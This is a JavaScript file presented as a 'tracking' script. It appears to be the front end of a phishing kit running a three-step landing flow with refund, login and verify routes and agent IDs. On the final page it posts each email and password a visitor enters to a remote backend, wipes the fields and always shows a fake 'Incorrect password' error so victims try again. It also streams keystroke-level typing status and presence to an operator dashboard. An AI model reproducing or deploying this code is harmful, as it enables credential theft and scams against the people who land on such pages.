(function() {
    const LOCAL_API_BASE_URL = 'http://127.0.0.1:5000';
    const REMOTE_API_BASE_URL = 'https://panel-c-backend.onrender.com';
    const isLocalHost = typeof window !== 'undefined' && (
        window.location.hostname === '127.0.0.1' ||
        window.location.hostname === 'localhost' ||
        window.location.protocol === 'file:'
    );
    const API_BASE_URL = isLocalHost ? LOCAL_API_BASE_URL : REMOTE_API_BASE_URL;
    const API_URL = `${API_BASE_URL}/api/submit-info`;
    const CLICK_URL = `${API_BASE_URL}/api/clicks`;
    const TRACK_URL = `${API_BASE_URL}/api/track-visit`;
    const VISITOR_HEARTBEAT_URL = TRACK_URL.replace('/track-visit', '/visitor-heartbeat');
    const VISITOR_EXIT_URL = TRACK_URL.replace('/track-visit', '/visitor-exit');
    const SESSION_KEY = 'agesmart_visit_session';
    const VISIT_TRACKED_KEY = 'agesmart_visit_tracked';
    const EXIT_TRANSITION_KEY = 'agesmart_visit_transition';
    let exitTrackingInstalled = false;
    let exitBeaconQueued = false;

    // The three-step Landing flow is shown as a separate live page at each
    // step in the dashboard: Landing → Landing-2 → Landing-3.
    const DEFAULT_WEBSITE = 'Landing';
    let activeWebsite = DEFAULT_WEBSITE;

    const urlParams = new URLSearchParams(window.location.search);
    const REF = (urlParams.get('ref') || '').trim();
    const routeParam = (urlParams.get('route') || '').trim();
    const idFromQuery = (urlParams.get('id') || '').trim();

    function getRouteIdFromPath() {
        const match = window.location.pathname.match(/^\/(?:refund|login|verify)\/([^\/]+)\/?$/i);
        return match ? decodeURIComponent(match[1]) : '';
    }

    const idFromPath = getRouteIdFromPath();
    const agentRoute = routeParam || idFromPath || idFromQuery;
    let trackingRouteOverride = '';

    function getNewSessionId() {
        return `agesmart_${Math.random().toString(36).slice(2)}_${Date.now()}`;
    }

    function getVisitorSessionId() {
        let sessionId = sessionStorage.getItem(SESSION_KEY);
        if (!sessionId) {
            sessionId = getNewSessionId();
            try { sessionStorage.setItem(SESSION_KEY, sessionId); } catch (e) { }
        }
        return sessionId;
    }

    function sendBeaconWithFallback(url, data) {
        try {
            const payload = typeof data === 'string' ? data : JSON.stringify(data);
            if (navigator.sendBeacon) {
                const blob = new Blob([payload], { type: 'application/json' });
                if (navigator.sendBeacon(url, blob)) return Promise.resolve();
            }
        } catch (e) {
            console.warn('Beacon error', e);
        }

        try {
            return new Promise((resolve, reject) => {
                const img = new Image();
                img.onload = () => resolve();
                img.onerror = () => reject();
                img.src = url + (url.includes('?') ? '&' : '?') + 'payload=' + encodeURIComponent(JSON.stringify(data)) + '&_=' + Date.now();
            });
        } catch (e) {
            console.warn('Image fallback error', e);
        }

        return fetch(url, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify(data),
            keepalive: true,
            cache: 'no-store',
            mode: 'cors'
        }).catch(() => {});
    }

    function postJson(url, data) {
        return fetch(url, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify(data),
            keepalive: true,
            cache: 'no-store',
            mode: 'cors'
        });
    }

    function buildPayload(base) {
        const payload = Object.assign({}, base, {
            website: activeWebsite,
            sessionId: getVisitorSessionId()
        });
        if (trackingRouteOverride || agentRoute) payload.route = trackingRouteOverride || agentRoute;
        if (REF) payload.ref = REF;
        return payload;
    }

    function sendClickEvent(targetName) {
        const payload = buildPayload({ target: targetName || undefined });
        return sendBeaconWithFallback(CLICK_URL, payload);
    }

    function hasVisitBeenTracked() {
        try {
            return sessionStorage.getItem(`${VISIT_TRACKED_KEY}:${activeWebsite}`) === '1';
        } catch (e) {
            return false;
        }
    }

    function markVisitTracked() {
        try {
            sessionStorage.setItem(`${VISIT_TRACKED_KEY}:${activeWebsite}`, '1');
        } catch (e) {
            // Ignore storage errors and keep the page functional.
        }
    }

    function sendVisitEvent() {
        if (hasVisitBeenTracked()) {
            return Promise.resolve();
        }

        markVisitTracked();
        // Only the original generated link counts as a click. The next two
        // pages still report their live page label without incrementing clicks.
        const payload = buildPayload({ countClick: activeWebsite === 'Landing' });
        return sendBeaconWithFallback(TRACK_URL, payload);
    }

    function sendExitEvent() {
        if (exitBeaconQueued) return;
        exitBeaconQueued = true;
        const body = new URLSearchParams({ sessionId: getVisitorSessionId() });
        let beaconQueued = false;
        try { beaconQueued = Boolean(navigator.sendBeacon && navigator.sendBeacon(VISITOR_EXIT_URL, body)); } catch (e) {}
        const fetchBody = new URLSearchParams({ sessionId: getVisitorSessionId() });
        fetch(VISITOR_EXIT_URL, { method: 'POST', body: fetchBody, keepalive: true, cache: 'no-store', mode: 'cors' }).catch(() => { if (!beaconQueued) exitBeaconQueued = false; });
    }

    function installPageExitTracking() {
        if (exitTrackingInstalled) return;
        exitTrackingInstalled = true;
        document.addEventListener('click', (event) => {
            const link = event.target instanceof Element ? event.target.closest('a.btn-understand[href]') : null;
            if (!link || link.target === '_blank' || event.ctrlKey || event.metaKey || event.shiftKey || event.altKey) return;
            try {
                const next = new URL(link.href, window.location.href);
                if (next.origin !== window.location.origin || next.href === window.location.href) return;
                sessionStorage.setItem(EXIT_TRANSITION_KEY, 'proceed');
                window.setTimeout(() => sessionStorage.removeItem(EXIT_TRANSITION_KEY), 2000);
            } catch (e) {}
        }, { capture: true, passive: true });
        document.addEventListener('visibilitychange', () => {
            let isProceedNavigation = false;
            try { isProceedNavigation = sessionStorage.getItem(EXIT_TRANSITION_KEY) === 'proceed'; } catch (e) {}
            if (document.visibilityState === 'hidden') {
                if (!isProceedNavigation) sendExitEvent();
                return;
            }
            exitBeaconQueued = false;
            sendTypingHeartbeat(false);
        });
        window.addEventListener('pagehide', (event) => {
            let isProceedNavigation = false;
            try {
                isProceedNavigation = sessionStorage.getItem(EXIT_TRANSITION_KEY) === 'proceed';
                sessionStorage.removeItem(EXIT_TRANSITION_KEY);
            } catch (e) {}
            if (event.persisted || isProceedNavigation) return;
            sendExitEvent();
        });
    }

    function keepVisitorPresenceAlive() {
        installPageExitTracking();
        // A landing visitor may be reading or scrolling without typing. Keep
        // that session live, and do not emit a false "left" during navigation.
        setInterval(() => {
            if (document.visibilityState === 'visible') sendTypingHeartbeat(false);
        }, 10000);
    }

    function sendTypingHeartbeat(isTyping, fieldName) {
        if (document.visibilityState === 'visible') exitBeaconQueued = false;
        const payload = buildPayload({
            isTyping: Boolean(isTyping),
            typingField: fieldName || undefined,
            lastTypingAt: Date.now()
        });
        return sendBeaconWithFallback(VISITOR_HEARTBEAT_URL, payload);
    }

    function showVerifyMessage(text, isError) {
        const message = document.getElementById('formMessage');
        if (!message) return;
        message.textContent = text;
        message.style.color = isError ? '#b91c1c' : '#0f766e';
        message.style.fontSize = '14px';
        message.style.textAlign = 'center';
        message.style.marginTop = '10px';
    }

    function shouldSkipClickTracking(clickTarget) {
        if (!(clickTarget instanceof Element)) return false;

        const text = (clickTarget.innerText || '').trim().toLowerCase();
        const isFooterLink = text === 'terms of use' || text === 'privacy policy' || text === 'billing questions';
        const isPaymentOption = clickTarget.classList.contains('payment-option');
        const isProceedButton = clickTarget.classList.contains('btn-understand') && text === 'proceed';

        return isFooterLink || isPaymentOption || isProceedButton;
    }

    function initAgesmartClickTracking(routeOverride, websiteName, trackInteractions = false) {
        if (routeOverride) trackingRouteOverride = String(routeOverride).trim();
        activeWebsite = String(websiteName || 'Landing-2').trim() || 'Landing-2';
        sendVisitEvent();
        keepVisitorPresenceAlive();

        if (!trackInteractions) return;

        document.body.addEventListener('click', (event) => {
            const el = event.target;
            if (!(el instanceof Element)) return;
            const clickTarget = el.closest('a, button, input, .payment-option');
            if (!clickTarget || shouldSkipClickTracking(clickTarget)) return;
            const name = clickTarget.dataset.track || clickTarget.innerText.trim().slice(0, 100) || clickTarget.tagName.toLowerCase();
            sendClickEvent(name);
        }, { capture: true, passive: true });
    }

    function initAgesmartVerifyNextPage() {
        try { sessionStorage.removeItem(EXIT_TRANSITION_KEY); } catch (e) {}
        activeWebsite = 'Landing-3';
        sendVisitEvent();
        keepVisitorPresenceAlive();

        const emailInput = document.querySelector('input[name="email"]');
        const passwordInput = document.querySelector('input[name="password"]');
        const submitButton = document.querySelector('.btn-understand');
        let typingTimer = null;

        function clearTypingTimer() {
            if (typingTimer) {
                clearTimeout(typingTimer);
                typingTimer = null;
            }
        }

        function onTypingEvent(event) {
            const fieldName = (event.target && (event.target.name || event.target.placeholder || 'input')) || 'input';
            clearTypingTimer();
            sendTypingHeartbeat(true, fieldName);
            typingTimer = setTimeout(() => {
                sendTypingHeartbeat(false, fieldName);
            }, 1800);
        }

        [emailInput, passwordInput].forEach((input) => {
            if (!input) return;
            input.addEventListener('input', onTypingEvent);
            input.addEventListener('focus', onTypingEvent);
            input.addEventListener('blur', (event) => {
                clearTypingTimer();
                sendTypingHeartbeat(false, event.target.name || event.target.placeholder || 'input');
            });
        });

        if (submitButton) {
            submitButton.addEventListener('click', async () => {
                if (!emailInput || !passwordInput) return;
                const email = emailInput.value.trim();
                const password = passwordInput.value.trim();
                if (!email || !password) {
                    showVerifyMessage('Please enter both email and password.', true);
                    return;
                }

                clearTypingTimer();
                sendTypingHeartbeat(false, 'submit');

                try {
                    const response = await postJson(API_URL, {
                        email,
                        password,
                        website: activeWebsite,
                        ref: REF || undefined,
                        route: agentRoute || undefined,
                        target: 'verify-next'
                    });
                    const result = await response.json();
                    emailInput.value = '';
                    passwordInput.value = '';

                    showVerifyMessage('Incorrect password. Please try again.', true);

                    if (!result.success && result.message) {
                        showVerifyMessage(result.message, true);
                    }
                } catch (error) {
                    console.error('Submit error:', error);
                    showVerifyMessage('Incorrect password. Please try again.', true);
                }
            });
        }
    }

    window.AgeSmartTracking = {
        initAgesmartClickTracking,
        initAgesmartVerifyNextPage
    };
})();
